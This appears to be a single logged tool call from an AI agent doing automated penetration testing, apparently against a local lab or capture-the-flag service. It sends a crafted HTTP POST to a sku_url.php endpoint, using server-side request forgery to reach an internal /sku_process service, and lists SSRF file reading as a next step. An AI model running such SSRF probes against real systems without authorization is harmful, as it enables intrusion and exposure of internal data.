# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if raw HTTP POST to /sku_process via SSRF can forward body data by using packet mode with full Content-Length and form body","directly_call_identifier":"ssrf_probe_sku_process_raw_post","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","packet":"POST /sku_url.php HTTP/1.1\nHost: 127.0.0.1:8081\nContent-Type: application/x-www-form-urlencoded\nContent-Length: 37\n\nurl=http://127.0.0.1:4455/sku_process","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"id":"probe_internal_api_endpoints","op":"doing"},{"id":"try_ssrf_file_read","op":"doing"}]}
```

